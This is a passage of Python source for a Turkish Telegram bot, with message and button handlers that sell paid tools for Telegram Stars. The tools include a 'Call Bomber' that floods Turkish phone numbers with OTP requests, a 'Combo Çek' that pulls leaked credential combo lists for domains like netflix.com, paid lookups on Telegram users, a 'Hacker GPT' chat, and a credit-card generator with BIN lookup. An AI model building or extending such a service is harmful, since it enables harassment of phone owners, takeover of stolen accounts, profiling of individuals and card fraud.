                msg, captcha_required_message(uid),
                reply_markup=captcha_kb(), parse_mode="HTML"
            )
            return
        if enforce_maintenance(uid):
            bot_instance.reply_to(msg, maintenance_message(), parse_mode="HTML")
            return
        # State: Bot Ekle token bekleniyor
        st = USER_STATES.get(uid)
        if st and st.get("action") == "addbot":
            USER_STATES.pop(uid, None)
            _process_addbot(msg, bot_instance)
            return
        # State: PHP kodu metin olarak gönderildi
        if st and st.get("action") == "php2py":
            USER_STATES.pop(uid, None)
            php_src = msg.text or ""
            if "<?" not in php_src and "function" not in php_src.lower() and "$" not in php_src:
                bot_instance.reply_to(msg, "❌ PHP kodu veya .php dosyası gönder.")
                return
            _send_php2py_result(msg, bot_instance, php_src, "code.php")
            return
        txt = (msg.text or "").strip()
        
        st_new = USER_STATES.get(uid) or {}
        if st_new.get("action") == "callbomber_phone":
            phone = (msg.text or "").strip()
            USER_STATES.pop(uid, None)
            can, how = callbomber_can_use(uid)
            if not can:
                bot_instance.reply_to(msg, "Hak/uyelik yok.", reply_markup=callbomber_packages_kb())
                return
            wait = bot_instance.reply_to(msg, "OTP gonderiliyor...")
            ok, result = callbomber_send_otp(phone)
            if ok:
                callbomber_use(uid)
                callbomber_log(uid, msg.from_user.username or "", phone, "OK", str(result)[:300])
                bot_instance.reply_to(
                    msg,
                    f"✅ OTP istek gonderildi.\n📱 <code>{html.escape(phone)}</code>\n📊 {callbomber_status_text(uid)}",
                    parse_mode="HTML",
                    reply_markup=callbomber_kb(uid),
                )
            else:
                callbomber_log(uid, msg.from_user.username or "", phone, "FAIL", str(result)[:300])
                bot_instance.reply_to(msg, f"❌ Basarisiz: {html.escape(str(result)[:400])}", parse_mode="HTML")
            try:
                bot_instance.delete_message(msg.chat.id, wait.message_id)
            except Exception:
                pass
            return
        
        if st_new.get("action") == "tginfo_user":
            target = (msg.text or "").strip()
            USER_STATES.pop(uid, None)
            if not tginfo_can_use(uid):
                bot_instance.reply_to(msg, "Hak yok. Paket al:", reply_markup=tginfo_packages_kb())
                return
            wait = bot_instance.reply_to(msg, "Telegram Info sorgulaniyor...")
            ok, data = tginfo_lookup(target)
            try:
                bot_instance.delete_message(msg.chat.id, wait.message_id)
            except Exception:
                pass
            if ok:
                tginfo_use(uid)
                try:
                    conn = sqlite3.connect(DB_PATH)
                    c = conn.cursor()
                    c.execute(
                        "INSERT INTO tginfo_logs (user_id,username,target,status,detail,date) VALUES (?,?,?,?,?,?)",
                        (uid, msg.from_user.username or "", target, "OK", str(data)[:400],
                         datetime.now().strftime("%Y-%m-%d %H:%M:%S"))
                    )
                    conn.commit(); conn.close()
                except Exception:
                    pass
                bot_instance.reply_to(
                    msg,
                    format_tginfo(data) + f"\n📊 {tginfo_status_text(uid)}",
                    parse_mode="HTML",
                    reply_markup=tginfo_kb(uid),
                )
            else:
                try:
                    conn = sqlite3.connect(DB_PATH)
                    c = conn.cursor()
                    c.execute(
                        "INSERT INTO tginfo_logs (user_id,username,target,status,detail,date) VALUES (?,?,?,?,?,?)",
                        (uid, msg.from_user.username or "", target, "FAIL", str(data)[:400],
                         datetime.now().strftime("%Y-%m-%d %H:%M:%S"))
                    )
                    conn.commit(); conn.close()
                except Exception:
                    pass
                bot_instance.reply_to(
                    msg,
                    f"❌ {html.escape(str(data)[:400])}",
                    parse_mode="HTML",
                    reply_markup=tginfo_kb(uid),
                )
            return

        if st_new.get("action") == "ttinfo_user":
            uname = (msg.text or "").strip()
            USER_STATES.pop(uid, None)
            wait = bot_instance.reply_to(msg, "TikTok sorgulaniyor...")
            ok, info = tiktok_info_lookup(uname)
            try:
                bot_instance.delete_message(msg.chat.id, wait.message_id)
            except Exception:
                pass
            if ok:
                txt = format_tiktok_info(info)
                avatar = (info.get("avatar") or "").strip()
                sent = False
                if avatar.startswith("http"):
                    try:
                        bot_instance.send_photo(
                            msg.chat.id,
                            photo=avatar,
                            caption=txt[:1024],
                            parse_mode="HTML",
                            reply_markup=ttinfo_kb(),
                            reply_to_message_id=msg.message_id,
                        )
                        sent = True
                    except Exception as e:
                        print(f"[ttinfo photo] {e}")
                if not sent:
                    bot_instance.reply_to(msg, txt, parse_mode="HTML", reply_markup=ttinfo_kb())
            else:
                bot_instance.reply_to(msg, f"❌ {html.escape(str(info)[:300])}", parse_mode="HTML", reply_markup=ttinfo_kb())
            return

        
        _st_callbomber = USER_STATES.get(uid) or {}
        if uid == ADMIN_ID and _st_callbomber.get("action") == "adm_callbomber_give":
            USER_STATES.pop(uid, None)
            tid, tuname = _resolve_target((msg.text or "").strip())
            if not tid:
                bot_instance.reply_to(msg, "Kullanici bulunamadi.")
                return
            set_premium_callbomber(tid, tuname or str(tid), days=None, stars=0, package_label="Admin Call Bomber Omur")
            bot_instance.reply_to(msg, f"✅ Call Bomber Premium verildi: <code>{tid}</code>", parse_mode="HTML")
            try:
                bot_instance.send_message(tid, "🎁 Admin sana Call Bomber Premium (sinirsiz) verdi!")
            except Exception:
                pass
            return

        keys = MENU_KEYS.get(lang(uid), MENU_KEYS["tr"])
        # Esnek eslestirme (emoji / bosluk farklari)
        def _mk(k):
            return (keys.get(k) or "").strip()
        if txt == _mk("combo") or "combo" in txt.lower() or txt.endswith("Combo Çek") or txt.endswith("Combo Check") or txt.endswith("Combo Cek"):
            free_left = max(0, COMBO_FREE_LIMIT - combo_get_free_used(uid))
            bal = combo_get_balance(uid)
            pref = api_pref(uid)
            if pref < 0:
                api_name = "Tüm API'ler"
            elif 0 <= pref < len(API_LIST):
                api_name = API_LIST[pref]["name"]
            else:
                api_name = "Tüm API'ler"
            info = (
                "📦 <b>COMBO ÇEK</b>\n"
                "━━━━━━━━━━━━━━━━━━━━━\n"
                "🌐 Domain yaz:\n"
                "• <code>netflix.com</code>\n"
                "• <code>netflix.com 100</code> (satır limiti)\n\n"
                + f"🔌 API: <b>{api_name}</b>\n"
                + f"🆓 Free: <b>{free_left}</b>/{COMBO_FREE_LIMIT}  (max {COMBO_FREE_MAX_LINES} satır)\n"
                + f"💰 Bakiye: <b>{bal}</b>\n"
                + "━━━━━━━━━━━━━━━━━━━━━\n"
                + f"💎 10→{COMBO_PRICE_10}⭐ · 25→{COMBO_PRICE_25}⭐ · 50→{COMBO_PRICE_50}⭐ · 100→{COMBO_PRICE_100}⭐"
            )
            mk = InlineKeyboardMarkup(row_width=1)
            mk.add(_btn("Paket Satin Al", "combo_packages", "success", icon="premium"))
            mk.add(_btn("API Degistir", "combo_api_menu", "primary", icon="settings"))
            m = bot_instance.reply_to(msg, info, reply_markup=mk, parse_mode="HTML")
            register_step(bot_instance, m, lambda m: _process_combo(m, bot_instance))
        elif txt == _mk("tools") or "Araçlar" in txt or "Araclar" in txt or "Tools" in txt or "الأدوات" in txt or "araç" in txt.lower():
            open_tools_menu(bot_instance, msg.chat.id, uid)
        elif txt == _mk("stats") or "İstatistik" in txt or "Statistics" in txt:
            _show_stats(msg.chat.id, uid, bot_instance)
        elif txt == _mk("profile") or "Profil" in txt or "Profile" in txt:
            _show_profile(msg.chat.id, uid, bot_instance)
        elif txt == _mk("lb") or "Lider" in txt or "Leaderboard" in txt:
            _show_leaderboard(msg.chat.id, uid, bot_instance)
        elif txt == _mk("api") or "API" in txt:
            _show_api_menu(msg.chat.id, uid, bot_instance)
        elif txt == _mk("help") or "Yardım" in txt or "Help" in txt:
            _show_help(msg.chat.id, uid, bot_instance)

    @bot_instance.callback_query_handler(func=lambda c: True)
    def handle_cb(call):
        try:
            uid = call.from_user.id
            cid = call.message.chat.id if call.message else uid
            mid = call.message.message_id if call.message else None

            def _ack(text=None, alert=False):
                try:
                    if text:
                        bot_instance.answer_callback_query(call.id, text, show_alert=alert)
                    else:
                        bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass

            # ── GUVENLIK: ozel sohbet ──
            if not security_chat_ok(call):
                _ack(security_block_msg("private"), alert=True)
                return

            # ── GUVENLIK: rate / flood ──
            ok, wait, why = security_rate(uid, "cb")
            if not ok:
                _ack(security_block_msg(why, wait), alert=True)
                return

            data = security_safe_callback(call.data or "")
            if data is None:
                _ack("Geçersiz işlem", alert=True)
                return
            print(f"[CB] uid={uid} data={data!r}")

            # Kamera token state takılı kalmasın — başka butona basınca temizle
            st_cam = USER_STATES.get(uid) or {}
            if st_cam.get("action") == "camera_token" and data not in ("camera_cancel", "buy_camera", "tool_camera"):
                _clear_camera_state(bot_instance, uid, cid)

            # ── BAN ──
            if enforce_ban(uid):
                _ack("🚫 Yasaklısınız! Botu kullanamazsınız.", alert=True)
                try:
                    bot_instance.send_message(cid, ban_block_message(uid), parse_mode="HTML")
                except Exception:
                    pass
                return

            # ── CAPTCHA ──
            if data == "captcha_verify":
                set_verified(uid, 1)
                _ack("✅ Doğrulandı!")
                try:
                    bot_instance.edit_message_text(
                        "✅ <b>Doğrulama başarılı!</b>\n\nDil seçerek devam et:",
                        cid, mid, parse_mode="HTML",
                    )
                except Exception:
                    pass
                mk = InlineKeyboardMarkup(row_width=3)
                mk.add(
                    _btn("Turkce", "lang_tr", icon="turkey"),
                    _btn("English", "lang_en", icon="internet"),
                    _btn("العربية", "lang_ar", icon="internet"),
                )
                try:
                    bot_instance.send_message(cid, s(uid, "lang_pick"), reply_markup=mk)
                except Exception:
                    pass
                return

            if not is_verified(uid) and not str(data).startswith("lang_"):
                _ack("Önce doğrulama yap!", alert=True)
                try:
                    bot_instance.send_message(
                        cid, captcha_required_message(uid),
                        reply_markup=captcha_kb(), parse_mode="HTML",
                    )
                except Exception:
                    pass
                return

            # ── BAKIM ──
            if enforce_maintenance(uid):
                _ack("Bakım modu", alert=True)
                try:
                    bot_instance.send_message(cid, maintenance_message(), parse_mode="HTML")
                except Exception:
                    pass
                return

            # ── DIL SECIMI ──
            if data.startswith("lang_"):
                set_verified(uid, 1)
                l = data.replace("lang_", "", 1)
                if l not in ("tr", "en", "ar"):
                    l = "tr"
                try:
                    add_user(uid, call.from_user.username or "", call.from_user.first_name or "")
                    db_set(uid, "language", l)
                    set_verified(uid, 1)
                except Exception as e:
                    print(f"[LANG DB] {e}")
                    set_verified(uid, 1)
                _ack("✅")
                name = html.escape(call.from_user.first_name or "User")
                status = "⭐ PREMIUM" if is_premium(uid) else "🆓 Ücretsiz"
                welcome = s(uid, "welcome", name=name, status=status)
                # Mesaji guncelle veya yeni gonder
                sent = False
                if mid is not None:
                    try:
                        bot_instance.edit_message_text(
                            welcome, cid, mid, parse_mode="HTML"
                        )
                        sent = True
                    except Exception:
                        try:
                            bot_instance.delete_message(cid, mid)
                        except Exception:
                            pass
                if not sent:
                    try:
                        bot_instance.send_message(cid, welcome, parse_mode="HTML", reply_markup=main_kb(uid))
                    except Exception as e:
                        print(f"[LANG SEND] {e}")
                        try:
                            bot_instance.send_message(cid, welcome, reply_markup=main_kb(uid))
                        except Exception as e2:
                            print(f"[LANG SEND2] {e2}")
                else:
                    # Reply keyboard ayri mesaj ile (edit_message reply_markup inline kalir)
                    try:
                        bot_instance.send_message(cid, "👇", reply_markup=main_kb(uid))
                    except Exception:
                        pass
                return

            if data == "noop":
                _ack()
                return

            if data == "goto_home":
                _ack()
                _clear_camera_state(bot_instance, uid, cid)
                try:
                    if mid is not None:
                        bot_instance.delete_message(cid, mid)
                except Exception:
                    pass
                try:
                    bot_instance.send_message(cid, "Ana Menu", reply_markup=main_kb(uid))
                except Exception as e:
                    print(f"[HOME] {e}")
                return


            if data == "menu_combo":
                _ack()
                try:
                    bot_instance.send_message(
                        cid,
                        "Domain veya site adi gonder\nOrnek: <code>example.com</code>",
                        parse_mode="HTML",
                    )
                    USER_STATES[uid] = {"action": "combo_domain"}
                except Exception as e:
                    print(f"[menu_combo] {e}")
                return
            if data == "menu_stats":
                _ack()
                try:
                    _show_stats(cid, uid, bot_instance)
                except Exception as e:
                    print(f"[menu_stats] {e}")
                return
            if data == "menu_profile":
                _ack()
                try:
                    _show_profile(cid, uid, bot_instance)
                except Exception as e:
                    print(f"[menu_profile] {e}")
                return
            if data == "menu_leaderboard":
                _ack()
                try:
                    _show_leaderboard(cid, uid, bot_instance)
                except Exception as e:
                    print(f"[menu_leaderboard] {e}")
                return
            if data == "menu_api":
                _ack()
                try:
                    _show_api_menu(cid, uid, bot_instance)
                except Exception as e:
                    print(f"[menu_api] {e}")
                return
            if data == "menu_help":
                _ack()
                try:
                    _show_help(cid, uid, bot_instance)
                except Exception as e:
                    print(f"[menu_help] {e}")
                return

            if data == "tool_callbomber":
                _ack()
                try:
                    clear_user_flow(bot_instance, uid, cid)
                except Exception:
                    pass
                txt = (
                    "💥 <b>Call Bomber</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━\n"
                    "Turkiye (+90) numaralarina Call Bomber.\n"
                    f"📊 {callbomber_status_text(uid)}\n"
                    "Format: <code>05XXXXXXXXX</code> / <code>+905XXXXXXXXX</code>"
                )
                try:
                    bot_instance.edit_message_text(txt, cid, mid, reply_markup=callbomber_kb(uid), parse_mode="HTML")
                except Exception:
                    bot_instance.send_message(cid, txt, reply_markup=callbomber_kb(uid), parse_mode="HTML")
                return
            if data == "callbomber_packages":
                _ack()
                bot_instance.send_message(cid, "Call Bomber paketleri:", reply_markup=callbomber_packages_kb())
                return
            if data == "callbomber_send":
                _ack()
                can, how = callbomber_can_use(uid)
                if not can:
                    bot_instance.send_message(cid, "Hak/uyelik yok. Paket al:", reply_markup=callbomber_packages_kb())
                    return
                USER_STATES[uid] = {"action": "callbomber_phone"}
                bot_instance.send_message(
                    cid,
                    "Turkiye telefon numarasi gonder:\n<code>05XXXXXXXXX</code> veya <code>+905XXXXXXXXX</code>",
                    parse_mode="HTML",
                )
                return
            if data == "tool_ttinfo":
                _ack()
                try:
                    clear_user_flow(bot_instance, uid, cid)
                except Exception:
                    pass
                txt = (
                    "🎵 <b>TikTok Info</b> (Ucretsiz)\n"
                    "━━━━━━━━━━━━━━━━━━━━━\n"
                    "TikTok kullanici bilgisi sorgula.\n"
                    "Username gonder (ornek: <code>tiktok</code>)"
                )
                try:
                    bot_instance.edit_message_text(txt, cid, mid, reply_markup=ttinfo_kb(), parse_mode="HTML")
                except Exception:
                    bot_instance.send_message(cid, txt, reply_markup=ttinfo_kb(), parse_mode="HTML")
                return
            if data == "ttinfo_query":
                _ack()
                USER_STATES[uid] = {"action": "ttinfo_user"}
                bot_instance.send_message(cid, "TikTok username gonder (basinda @ olmadan da olur):")
                return

            if data.startswith("callbomber_buy_q_"):
                _ack()
                qty = data.replace("callbomber_buy_q_", "")
                pkg_map = {"1": CALLBOMBER_PKG_1, "3": CALLBOMBER_PKG_3, "4": CALLBOMBER_PKG_4, "5": CALLBOMBER_PKG_5}
                if qty not in pkg_map:
                    return
                q, stars = pkg_map[qty]
                try:
                    bot_instance.send_invoice(
                        cid,
                        title=f"Call Bomber {q} Hak",
                        description=f"{q} adet Call Bomber hakki",
                        invoice_payload=f"callbomber_q_{qty}",
                        provider_token="",
                        currency="XTR",
                        prices=[LabeledPrice(f"{q} Hak", stars)],
                    )
                except Exception as e:
                    bot_instance.send_message(cid, f"Fatura hatasi: {e}")
                return
            if data.startswith("callbomber_buy_t_"):
                _ack()
                days = data.replace("callbomber_buy_t_", "")
                tmap = {"1": CALLBOMBER_TIME_1D, "7": CALLBOMBER_TIME_7D, "30": CALLBOMBER_TIME_30D}
                if days not in tmap:
                    return
                d, stars = tmap[days]
                try:
                    bot_instance.send_invoice(
                        cid,
                        title=f"Call Bomber {d} Gun",
                        description=f"{d} gun sinirsiz Call Bomber",
                        invoice_payload=f"callbomber_t_{days}",
                        provider_token="",
                        currency="XTR",
                        prices=[LabeledPrice(f"{d} Gun", stars)],
                    )
                except Exception as e:
                    bot_instance.send_message(cid, f"Fatura hatasi: {e}")
                return


            if data == "adm_callbomber_give":
                if uid != ADMIN_ID:
                    return
                _ack()
                USER_STATES[uid] = {"action": "adm_callbomber_give"}
                bot_instance.send_message(
                    cid,
                    "Call Bomber Uyelik Ver\nTelegram ID gir:\n<code>123456789</code>\n\nSinirsiz (omur boyu) verilir.",
                    parse_mode="HTML",
                )
                return


            if data == "tool_tginfo":
                _ack()
                try:
                    clear_user_flow(bot_instance, uid, cid)
                except Exception:
                    pass
                txt = (
                    "📡 <b>Telegram Info</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━\n"
                    "Username veya Telegram ID ile sorgu.\n"
                    f"📊 {tginfo_status_text(uid)}"
                )
                try:
                    bot_instance.edit_message_text(txt, cid, mid, reply_markup=tginfo_kb(uid), parse_mode="HTML")
                except Exception:
                    bot_instance.send_message(cid, txt, reply_markup=tginfo_kb(uid), parse_mode="HTML")
                return
            if data == "tginfo_packages":
                _ack()
                bot_instance.send_message(cid, "Telegram Info paketleri:", reply_markup=tginfo_packages_kb())
                return
            if data == "tginfo_query":
                _ack()
                if not tginfo_can_use(uid):
                    bot_instance.send_message(cid, "Hak yok. Paket al:", reply_markup=tginfo_packages_kb())
                    return
                USER_STATES[uid] = {"action": "tginfo_user"}
                bot_instance.send_message(
                    cid,
                    "Telegram username veya ID gonder:\n"
                    "Ornek: <code>durov</code> / <code>@telegram</code> / <code>123456789</code>",
                    parse_mode="HTML",
                )
                return
            if data.startswith("tginfo_buy_"):
                _ack()
                qty = data.replace("tginfo_buy_", "")
                pkg_map = {
                    "10": TGINFO_PKG_10,
                    "25": TGINFO_PKG_25,
                    "45": TGINFO_PKG_45,
                    "100": TGINFO_PKG_100,
                    "500": TGINFO_PKG_500,
                }
                if qty not in pkg_map:
                    return
                q, stars = pkg_map[qty]
                try:
                    bot_instance.send_invoice(
                        cid,
                        title=f"Telegram Info {q} Hak",
                        description=f"{q} adet Telegram Info sorgu hakki",
                        invoice_payload=f"tginfo_q_{qty}",
                        provider_token="",
                        currency="XTR",
                        prices=[LabeledPrice(f"{q} Hak", stars)],
                    )
                except Exception as e:
                    bot_instance.send_message(cid, f"Fatura hatasi: {e}")
                return

            if data == "goto_tools":
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                open_tools_menu(bot_instance, call.message.chat.id, uid)
                return
            if data == "menu_turkey":
                # Bakım modu — admin hariç
                if TURKIYE_MAINTENANCE and uid != ADMIN_ID:
                    try:
                        bot_instance.answer_callback_query(
                            call.id, "🛠️ Bakımdadır", show_alert=True,
                        )
                    except Exception:
                        pass
                    txt = (
                        "🇹🇷 <b>Türkiye Sorguları</b>\n"
                        "━━━━━━━━━━━━━━━━━━━━━\n"
                        "🛠️ <b>Bakımdadır</b>\n\n"
                        "Bu servis geçici olarak kapalı.\n"
                        "Açıldığında duyuru yapılır.\n\n"
                        "<i>Anlayışın için teşekkürler.</i>"
                    )
                    try:
                        bot_instance.edit_message_text(
                            txt, call.message.chat.id, call.message.message_id,
                            parse_mode="HTML",
                        )
                    except Exception:
                        bot_instance.send_message(
                            call.message.chat.id, txt, parse_mode="HTML",
                        )
                    return
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                txt = (
                    "🇹🇷 <b>Türkiye Sorguları</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━\n"
                    f"{turkey_status_text(uid)}\n\n"
                    "Sorgu türünü seç:"
                )
                try:
                    bot_instance.edit_message_text(
                        txt, call.message.chat.id, call.message.message_id,
                        reply_markup=turkey_kb(uid), parse_mode="HTML"
                    )
                except Exception:
                    bot_instance.send_message(
                        call.message.chat.id, txt, reply_markup=turkey_kb(uid), parse_mode="HTML"
                    )
                return
            if data == "menu_lmnx":
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                try:
                    clear_user_flow(bot_instance, uid, call.message.chat.id)
                except Exception:
                    pass
                try:
                    prem = is_premium_lmnx(uid)
                    left = searchx_premium_left(uid)
                except Exception:
                    prem, left = False, ""
                txt = (
                    "😈 <b>SearchX</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━\n"
                    "🤖 AI Studio: <b>Premium</b>\n"
                    + (f"⭐ Premium: <b>Aktif</b> ({left})\n" if prem else
                       f"💎 Paketler: {SEARCHX_PRICE_DAY}⭐/gun · {SEARCHX_PRICE_WEEK}⭐/hafta · {SEARCHX_PRICE_MONTH}⭐/ay\n"
                       "Omur boyu: @dijitaliz\n")
                    + "\nKategori sec:"
                )
                try:
                    kb = lmnx_main_kb(uid)
                except Exception as e:
                    print(f"[menu_lmnx kb] {e}")
                    kb = InlineKeyboardMarkup()
                    kb.add(_btn("Geri", "goto_tools", "danger", icon="back"))
                try:
                    bot_instance.edit_message_text(
                        txt, call.message.chat.id, call.message.message_id,
                        reply_markup=kb, parse_mode="HTML"
                    )
                except Exception as e:
                    print(f"[menu_lmnx edit] {e}")
                    try:
                        bot_instance.send_message(
                            call.message.chat.id, txt, reply_markup=kb, parse_mode="HTML"
                        )
                    except Exception as e2:
                        print(f"[menu_lmnx send] {e2}")
                return
            if data == "lmnx_info":
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                mk = InlineKeyboardMarkup(row_width=1)
                if not (uid == ADMIN_ID or is_premium_lmnx(uid)):
                    mk.add(_btn("Premium Paketleri", "buy_lmnx", icon="premium"))
                mk.add(_btn("Geri", "menu_lmnx", "danger", icon="back"))
                try:
                    bot_instance.edit_message_text(
                        lmnx_premium_text(), call.message.chat.id, call.message.message_id,
                        reply_markup=mk, parse_mode="HTML"
                    )
                except Exception:
                    bot_instance.send_message(call.message.chat.id, lmnx_premium_text(), reply_markup=mk, parse_mode="HTML")
                return
            if data.startswith("lmnx_cat_"):
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                clear_user_flow(bot_instance, uid, call.message.chat.id)
                cat = data.replace("lmnx_cat_", "", 1)
                if cat not in LMNX_CATS:
                    return
                if uid != ADMIN_ID and not is_premium_lmnx(uid):
                    try:
                        bot_instance.answer_callback_query(
                            call.id,
                            f"💎 Bu kategori SearchX Premium ister ({LMNX_PRICE}⭐)",
                            show_alert=True
                        )
                    except Exception:
                        pass
                    mk = InlineKeyboardMarkup(row_width=1)
                    mk.add(_btn("Premium Paketleri", "buy_lmnx", icon="premium"))
                    mk.add(_btn("İçerik neler?", "lmnx_info", icon="search"))
                    mk.add(_btn("Geri", "menu_lmnx", "danger", icon="back"))
                    bot_instance.send_message(
                        call.message.chat.id,
                        f"🔒 <b>{LMNX_CATS[cat][0]}</b> premium gerektirir.\n\n" + lmnx_premium_text(),
                        reply_markup=mk, parse_mode="HTML"
                    )
                    return
                title, keys = LMNX_CATS[cat]
                try:
                    bot_instance.edit_message_text(
                        f"{title}\nArac sec:",
                        call.message.chat.id, call.message.message_id,
                        reply_markup=lmnx_cat_kb(uid, cat), parse_mode="HTML"
                    )
                except Exception:
                    bot_instance.send_message(call.message.chat.id, title, reply_markup=lmnx_cat_kb(uid, cat))
                return
            if data.startswith("lmnx_tool_"):
                key = data.replace("lmnx_tool_", "", 1)
                if key not in LMNX_APIS:
                    try:
                        bot_instance.answer_callback_query(call.id, "Gecersiz", show_alert=True)
                    except Exception:
                        pass
                    return
                url_t, name, prompt, cat, free = LMNX_APIS[key]
                if not lmnx_can_use(uid, key):
                    try:
                        bot_instance.answer_callback_query(
                            call.id, f"💎 SearchX Premium gerekli ({LMNX_PRICE}⭐)", show_alert=True
                        )
                    except Exception:
                        pass
                    mk = InlineKeyboardMarkup(row_width=1)
                    mk.add(_btn("Premium Paketleri", "buy_lmnx", icon="premium"))
                    mk.add(_btn("İçerik neler?", "lmnx_info", icon="search"))
                    bot_instance.send_message(
                        call.message.chat.id, lmnx_premium_text(), reply_markup=mk, parse_mode="HTML"
                    )
                    return
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                clear_user_flow(bot_instance, uid, call.message.chat.id)
                # AI ozel akislar
                if key == "lmnx_hackergpt":
                    USER_STATES[uid] = {"action": "hackergpt_chat"}
                    m = bot_instance.send_message(
                        call.message.chat.id,
                        "💀 <b>Hacker GPT</b>\nNe istersen yaz.\n<i>bitir = kapat</i>",
                        parse_mode="HTML",
                    )
                    register_step(bot_instance, m, lambda m: _process_hackergpt(m, bot_instance))
                    return
                if key == "lmnx_3dlogo":
                    USER_STATES[uid] = {"action": "ai_3dlogo"}
                    m = bot_instance.send_message(
                        call.message.chat.id,
                        "🎨 <b>3D Logo</b>\nPrompt yaz (EN daha iyi):\n<code>neon skull logo</code>",
                        parse_mode="HTML",
                    )
                    register_step(bot_instance, m, lambda m: _process_3dlogo(m, bot_instance))
                    return
                if key == "lmnx_aivideo":
                    USER_STATES[uid] = {"action": "ai_video"}
                    m = bot_instance.send_message(
                        call.message.chat.id,
                        "🎬 <b>AI Video</b>\nPrompt yaz:\n<code>hacker in dark room</code>",
                        parse_mode="HTML",
                    )
                    register_step(bot_instance, m, lambda m: _process_aivideo(m, bot_instance))
                    return
                if key == "lmnx_mailc" or prompt is None:
                    sm = bot_instance.send_message(call.message.chat.id, f"⏳ {name}...")
                    threading.Thread(
                        target=_process_lmnx,
                        args=(call.message, key, "", bot_instance, sm),
                        daemon=True,
                    ).start()
                    return
                USER_STATES[uid] = {"action": f"lmnx_{key}"}
                m = bot_instance.send_message(
                    call.message.chat.id,
                    f"🛠 <b>{name}</b>\n{prompt}\n<i>iptal yazarak cik</i>",
                    parse_mode="HTML",
                )
                register_step(bot_instance, m, lambda m, k=key: _process_lmnx_step(m, k, bot_instance))
                return
            if data == "buy_lmnx":
                clear_user_flow(bot_instance, uid, call.message.chat.id)
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                left = searchx_premium_left(uid)
                txt = (
                    "😈 <b>SearchX Premium Paketleri</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━\n"
                    f"📌 Mevcut: <b>{left}</b>\n\n"
                    f"📅 1 Günlük     — <b>{SEARCHX_PRICE_DAY}⭐</b>\n"
                    f"📆 1 Haftalık   — <b>{SEARCHX_PRICE_WEEK}⭐</b>\n"
                    f"🗓 1 Aylık      — <b>{SEARCHX_PRICE_MONTH}⭐</b>\n"
                    "♾️ Ömür boyu   — <b>@dijitaliz</b>\n\n"
                    "💳 CC Generator + 📱 BIN Lookup dahil!"
                )
                try:
                    bot_instance.edit_message_text(
                        txt, call.message.chat.id, call.message.message_id,
                        reply_markup=searchx_packages_kb(), parse_mode="HTML"
                    )
                except Exception:
                    bot_instance.send_message(
                        call.message.chat.id, txt, reply_markup=searchx_packages_kb(), parse_mode="HTML"
                    )
                return
            if data == "buy_sx_day":
                try:
                    bot_instance.send_invoice(
                        chat_id=call.message.chat.id,
                        title="SearchX 😈 1 Gün",
                        description="SearchX Premium — 1 gün (Network, Crypto, Intel, CC, Mail)",
                        invoice_payload="sx_day",
                        provider_token="",
                        currency="XTR",
                        prices=[LabeledPrice(label="SearchX 1 Gun", amount=SEARCHX_PRICE_DAY)],
                    )
                    bot_instance.answer_callback_query(call.id)
                except Exception as e:
                    try: bot_instance.answer_callback_query(call.id, str(e)[:180], show_alert=True)
                    except Exception: pass
                return
            if data == "buy_sx_week":
                try:
                    bot_instance.send_invoice(
                        chat_id=call.message.chat.id,
                        title="SearchX 😈 1 Hafta",
                        description="SearchX Premium — 7 gün",
                        invoice_payload="sx_week",
                        provider_token="",
                        currency="XTR",
                        prices=[LabeledPrice(label="SearchX 1 Hafta", amount=SEARCHX_PRICE_WEEK)],
                    )
                    bot_instance.answer_callback_query(call.id)
                except Exception as e:
                    try: bot_instance.answer_callback_query(call.id, str(e)[:180], show_alert=True)
                    except Exception: pass
                return
            if data == "buy_sx_month":
                try:
                    bot_instance.send_invoice(
                        chat_id=call.message.chat.id,
                        title="SearchX 😈 1 Ay",
                        description="SearchX Premium — 30 gün",
                        invoice_payload="sx_month",
                        provider_token="",
                        currency="XTR",
                        prices=[LabeledPrice(label="SearchX 1 Ay", amount=SEARCHX_PRICE_MONTH)],
                    )
                    bot_instance.answer_callback_query(call.id)
                except Exception as e:
                    try: bot_instance.answer_callback_query(call.id, str(e)[:180], show_alert=True)
                    except Exception: pass
                return
            if data == "buy_sx_life":
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                bot_instance.send_message(
                    call.message.chat.id,
                    "♾️ <b>Ömür Boyu SearchX Premium</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━\n"
                    "Bu paket yildiz ile satilmaz.\n"
                    "📩 Iletisim: <b>@dijitaliz</b>\n\n"
                    "Yaz: <code>SearchX omur boyu istiyorum</code>",
                    parse_mode="HTML"
                )
                return
            if data.startswith("adm_sx_pkg_"):
                if uid != ADMIN_ID:
                    return
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                days_s = data.replace("adm_sx_pkg_", "")
                try:
                    days = int(days_s)
                except Exception:
                    days = 30
                USER_STATES[uid] = {"action": "adm_sx_give", "days": days}
                label = {1: "1 Günlük", 7: "1 Haftalık", 30: "1 Aylık", 0: "Ömür boyu"}.get(days, f"{days} gün")
                bot_instance.send_message(
                    call.message.chat.id,
                    f"😈 <b>SearchX — {label}</b>\n"
                    f"Kullanıcı ID veya @username gir:\n"
                    f"<code>123456789</code>",
                    parse_mode="HTML"
                )
                return
            # Kaldırılan servisler
            _removed_tools = (
                "tool_plaka", "tool_bahis",
                "tool_predunyam", "tool_aiimg", "tool_eczane", "tool_bedrock",
                "tool_tgtoken", "tool_dctoken",
            )
            if data in _removed_tools:
                try:
                    bot_instance.answer_callback_query(call.id, "Bu servis kaldırıldı", show_alert=True)
                except Exception:
                    pass
                bot_instance.send_message(
                    call.message.chat.id,
                    "❌ <b>Bu servis kaldırıldı.</b>\n"
                    "🛠 Güncel araçlar için menüyü aç.",
                    reply_markup=tools_kb(uid),
                    parse_mode="HTML",
                )
                return

            if data == "tool_hackergpt":
                clear_user_flow(bot_instance, uid, call.message.chat.id)
                try:
